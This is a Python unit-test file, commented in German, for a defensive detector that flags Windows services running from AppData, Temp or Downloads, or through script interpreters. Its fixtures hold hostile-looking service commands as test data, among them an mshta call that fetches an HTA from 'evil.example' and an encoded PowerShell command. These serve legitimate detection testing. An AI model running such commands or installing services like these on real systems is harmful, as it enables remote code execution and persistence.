"""Tests für H5 — WindowsServiceHunt.

Ausfuehren: python -m unittest tests/test_windows_service_hunt.py -v

Testfälle:
  1.  AppData-Pfad → Finding
  2.  Temp-Pfad → Finding
  3.  Downloads-Pfad → Finding
  4.  powershell.exe im Pfad → Finding
  5.  wscript.exe im Pfad → Finding
  6.  mshta.exe im Pfad → Finding
  7.  Program Files → kein Finding
  8.  System32 ohne Interpreter → kein Finding
  9.  Leerer Pfad → kein Finding
 10.  Falscher artifact_type → wird ignoriert
 11.  Keine Artefakte → leere Liste
 12.  Dedup: gleicher Name (case-insensitive) → ein Finding
 13.  Mehrere verschiedene Dienste → mehrere Findings
 14.  Finding: korrekte Metadaten (rule_id, severity, confidence, category)
 15.  Finding: keine verbotenen Wörter
 16.  Evidence: mindestens 2 Objekte
 17.  Evidence: enthält Service-Name
 18.  Evidence: enthält BinaryPath
 19.  Evidence: source = 'security_check', check_id = 'windows_service'
 20.  Evidence: StartMode aus raw_ref vorhanden
 21.  Evidence: StartName aus raw_ref vorhanden
 22.  End-to-End via Adapter
 23.  build_default_hunt_engine() enthält WindowsServiceHunt
"""

import json
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from collectors.base_collector import CollectedArtifact
from findings import Finding
from hunting.artifact_adapters import security_results_to_artifacts

# ─────────────────────────────────────────────────────────────
# Fixtures
# ─────────────────────────────────────────────────────────────

_TS = "2026-05-28T12:00:00"


def _windows_service_artifact(
    name:       str = "SuspiciousSvc",
    path:       str = r"C:\Users\Admin\AppData\Local\evil.exe",
    start_mode: str = "Auto",
    start_name: str = "LocalSystem",
    reason:     str = "Nutzerpfad",
) -> CollectedArtifact:
    """windows_service-Artefakt — wie vom Adapter aus check_windows_services() erzeugt."""
    return CollectedArtifact(
        source        = "security_check",
        artifact_type = "windows_service",
        name          = name,
        value         = path,
        raw_ref       = json.dumps({
            "start_mode": start_mode,
            "start_name": start_name,
            "reason":     reason,
        }),
        timestamp     = _TS,
    )


def _services_warning(detail_lines: list[str]) -> list[dict]:
    """security_results mit status=warning und den übergebenen Detail-Zeilen."""
    return [{
        "id":     "windows_services",
        "title":  "Windows-Dienste",
        "status": "warning",
        "summary": f"{len(detail_lines)} pruefwuerdige(r) Dienst(e) gefunden.",
        "details": detail_lines,
        "recommendation": "Bitte prüfen.",
    }]


def _service_detail(
    name:       str = "EvilSvc",
    path:       str = r"C:\Users\Admin\AppData\Local\evil.exe",
    start_mode: str = "Auto",
    start_name: str = "LocalSystem",
    reason:     str = "Nutzerpfad",
) -> str:
    """Detail-Zeile im exakten Format von check_windows_services()."""
    return f"⚠ {name}  |  {path}  [{start_mode}|{start_name}]  ({reason})"


def _run_via_adapter(security_results: list[dict]) -> list[Finding]:
    """Adapter + Hunt Pipeline — simuliert den vollen Engine-Pfad."""
    from hunting.windows_service_hunt import WindowsServiceHunt
    artifacts = security_results_to_artifacts(security_results)
    return WindowsServiceHunt().hunt(artifacts)


# ═══════════════════════════════════════════════════════════
# Tests 1–6: Trigger-Fälle — Finding erwartet
# ═══════════════════════════════════════════════════════════

class TestWindowsServiceHuntTriggers(unittest.TestCase):

    def test_appdata_path_creates_finding(self):
        """Test 1: BinaryPath in AppData → Finding."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(
            name="AppDataSvc",
            path=r"C:\Users\Admin\AppData\Roaming\backdoor.exe",
        )
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "hunt_suspicious_windows_service")

    def test_temp_path_creates_finding(self):
        """Test 2: BinaryPath in Temp → Finding."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(
            name="TempSvc",
            path=r"C:\Windows\Temp\dropper.exe",
        )
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_downloads_path_creates_finding(self):
        """Test 3: BinaryPath in Downloads → Finding."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(
            name="DownloadSvc",
            path=r"C:\Users\Admin\Downloads\installer_svc.exe",
        )
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_powershell_in_path_creates_finding(self):
        """Test 4: powershell.exe im BinaryPath → Finding."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(
            name="PsSvc",
            path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -EncodedCommand abc",
            reason="Interpreter: powershell",
        )
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_wscript_in_path_creates_finding(self):
        """Test 5: wscript.exe im BinaryPath → Finding."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(
            name="WscriptSvc",
            path=r"C:\Windows\System32\wscript.exe C:\Users\payload.vbs",
            reason="Interpreter: wscript",
        )
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(len(findings), 1)

    def test_mshta_in_path_creates_finding(self):
        """Test 6: mshta.exe im BinaryPath → Finding."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(
            name="MshtaSvc",
            path=r"C:\Windows\System32\mshta.exe http://evil.example/svc.hta",
            reason="Interpreter: mshta",
        )
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(len(findings), 1)


# ═══════════════════════════════════════════════════════════
# Tests 7–11: Kein Finding erwartet
# ═══════════════════════════════════════════════════════════

class TestWindowsServiceHuntNoTrigger(unittest.TestCase):

    def test_program_files_no_finding(self):
        """Test 7: BinaryPath in Program Files → kein Finding."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(
            name="LegitSvc",
            path=r"C:\Program Files\Vendor\service.exe",
            reason="",
        )
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(findings, [])

    def test_system32_no_interpreter_no_finding(self):
        """Test 8: System32-Pfad ohne Interpreter → kein Finding."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(
            name="Svchost",
            path=r"C:\Windows\System32\svchost.exe -k netsvcs",
            reason="",
        )
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(findings, [])

    def test_empty_path_no_finding(self):
        """Test 9: Leerer BinaryPath → kein Finding (nicht beurteilbar)."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(name="EmptySvc", path="")
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(findings, [])

    def test_wrong_artifact_type_ignored(self):
        """Test 10: Falscher artifact_type → wird ignoriert."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = CollectedArtifact(
            source="security_check",
            artifact_type="scheduled_task",  # ← falsch
            name="SomeTask",
            value=r"C:\AppData\evil.exe",
            raw_ref=None,
            timestamp=_TS,
        )
        findings = WindowsServiceHunt().hunt([art])
        self.assertEqual(findings, [])

    def test_no_artifacts_empty_result(self):
        """Test 11: Keine Artefakte → leere Liste."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        findings = WindowsServiceHunt().hunt([])
        self.assertEqual(findings, [])


# ═══════════════════════════════════════════════════════════
# Tests 12–13: Dedup und Mehrfach-Findings
# ═══════════════════════════════════════════════════════════

class TestWindowsServiceHuntDedup(unittest.TestCase):

    def test_duplicate_name_deduplicated(self):
        """Test 12: Gleicher Service-Name (case-insensitive) → ein Finding."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art1 = _windows_service_artifact("EvilSvc", r"C:\AppData\a.exe")
        art2 = _windows_service_artifact("evilsvc", r"C:\Windows\Temp\b.exe")
        findings = WindowsServiceHunt().hunt([art1, art2])
        self.assertEqual(len(findings), 1)

    def test_multiple_different_services_multiple_findings(self):
        """Test 13: Drei verschiedene Dienste → drei Findings."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        arts = [
            _windows_service_artifact("Svc1", r"C:\AppData\a.exe"),
            _windows_service_artifact("Svc2", r"C:\Windows\Temp\b.exe"),
            _windows_service_artifact("Svc3", r"C:\Users\Admin\Downloads\c.exe"),
        ]
        findings = WindowsServiceHunt().hunt(arts)
        self.assertEqual(len(findings), 3)


# ═══════════════════════════════════════════════════════════
# Tests 14–21: Finding- und Evidence-Qualität
# ═══════════════════════════════════════════════════════════

class TestWindowsServiceHuntFindingQuality(unittest.TestCase):

    def test_finding_has_correct_metadata(self):
        """Test 14: severity=warning, confidence=medium, category=persistence, rule_id."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact()
        finding = WindowsServiceHunt().hunt([art])[0]
        self.assertEqual(finding.severity,   "warning")
        self.assertEqual(finding.confidence, "medium")
        self.assertEqual(finding.category,   "persistence")
        self.assertEqual(finding.rule_id,    "hunt_suspicious_windows_service")
        self.assertIsInstance(finding, Finding)

    def test_finding_no_forbidden_words(self):
        """Test 15: Finding enthält keine verbotenen Wörter."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact()
        finding = WindowsServiceHunt().hunt([art])[0]
        full_text = (
            finding.title + " " + finding.summary + " " + finding.recommendation
        ).lower()
        for word in ("malware", "infiziert", "gehackt", "kompromittiert", "virus"):
            with self.subTest(word=word):
                self.assertNotIn(word, full_text)

    def test_finding_has_at_least_two_evidence_objects(self):
        """Test 16: Finding enthält mindestens 2 strukturierte Evidence-Objekte."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact()
        finding = WindowsServiceHunt().hunt([art])[0]
        self.assertGreaterEqual(len(finding.evidence), 2)

    def test_evidence_contains_service_name(self):
        """Test 17: Evidence enthält den Service-Namen."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(name="SuperEvilService")
        finding = WindowsServiceHunt().hunt([art])[0]
        all_values = " ".join(e.value for e in finding.evidence)
        self.assertIn("SuperEvilService", all_values)

    def test_evidence_contains_binary_path(self):
        """Test 18: Evidence enthält den BinaryPath."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        path = r"C:\Users\Admin\AppData\Local\evil.exe"
        art = _windows_service_artifact(path=path)
        finding = WindowsServiceHunt().hunt([art])[0]
        path_ev = next(
            (e for e in finding.evidence if "BinaryPath" in e.title or "evil.exe" in e.value),
            None,
        )
        self.assertIsNotNone(path_ev, "Kein Evidence-Objekt mit BinaryPath gefunden")
        self.assertIn("evil.exe", path_ev.value)

    def test_evidence_source_and_check_id(self):
        """Test 19: Evidence.source = 'security_check', check_id = 'windows_service'."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact()
        finding = WindowsServiceHunt().hunt([art])[0]
        ev = finding.evidence[0]
        self.assertEqual(ev.source,   "security_check")
        self.assertEqual(ev.check_id, "windows_service")

    def test_evidence_contains_start_mode(self):
        """Test 20: Evidence enthält StartMode aus raw_ref."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(start_mode="Manual")
        finding = WindowsServiceHunt().hunt([art])[0]
        all_values = " ".join(e.value for e in finding.evidence)
        self.assertIn("Manual", all_values)

    def test_evidence_contains_start_name(self):
        """Test 21: Evidence enthält StartName aus raw_ref."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(start_name="NetworkService")
        finding = WindowsServiceHunt().hunt([art])[0]
        all_values = " ".join(e.value for e in finding.evidence)
        self.assertIn("NetworkService", all_values)

    def test_finding_title_contains_service_name(self):
        """Finding.title enthält den Service-Namen."""
        from hunting.windows_service_hunt import WindowsServiceHunt
        art = _windows_service_artifact(name="BackdoorService")
        finding = WindowsServiceHunt().hunt([art])[0]
        self.assertIn("BackdoorService", finding.title)


# ═══════════════════════════════════════════════════════════
# Tests 22–23: Integration und Engine-Registrierung
# ═══════════════════════════════════════════════════════════

class TestWindowsServiceHuntIntegration(unittest.TestCase):

    def test_end_to_end_via_adapter(self):
        """Test 22: security_results → Adapter → Hunt → Finding."""
        detail = _service_detail(
            "BackdoorSvc",
            r"C:\Users\Admin\AppData\Roaming\loader.exe",
            start_mode="Auto",
            start_name="LocalSystem",
            reason="Nutzerpfad",
        )
        findings = _run_via_adapter(_services_warning([detail]))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "hunt_suspicious_windows_service")

    def test_end_to_end_program_files_no_finding(self):
        """End-to-End: Program Files via Adapter → kein Finding."""
        detail = _service_detail(
            "LegitVendorSvc",
            r"C:\Program Files\Vendor\legit.exe",
            reason="",
        )
        findings = _run_via_adapter(_services_warning([detail]))
        self.assertEqual(findings, [])

    def test_default_engine_contains_windows_service_hunt(self):
        """Test 23: build_default_hunt_engine() enthält WindowsServiceHunt."""
        from hunting.default_engine import build_default_hunt_engine
        from hunting.windows_service_hunt import WindowsServiceHunt
        engine = build_default_hunt_engine()
        hunt_types = {type(h) for h in engine._hunts}
        self.assertIn(WindowsServiceHunt, hunt_types)


if __name__ == "__main__":
    unittest.main()
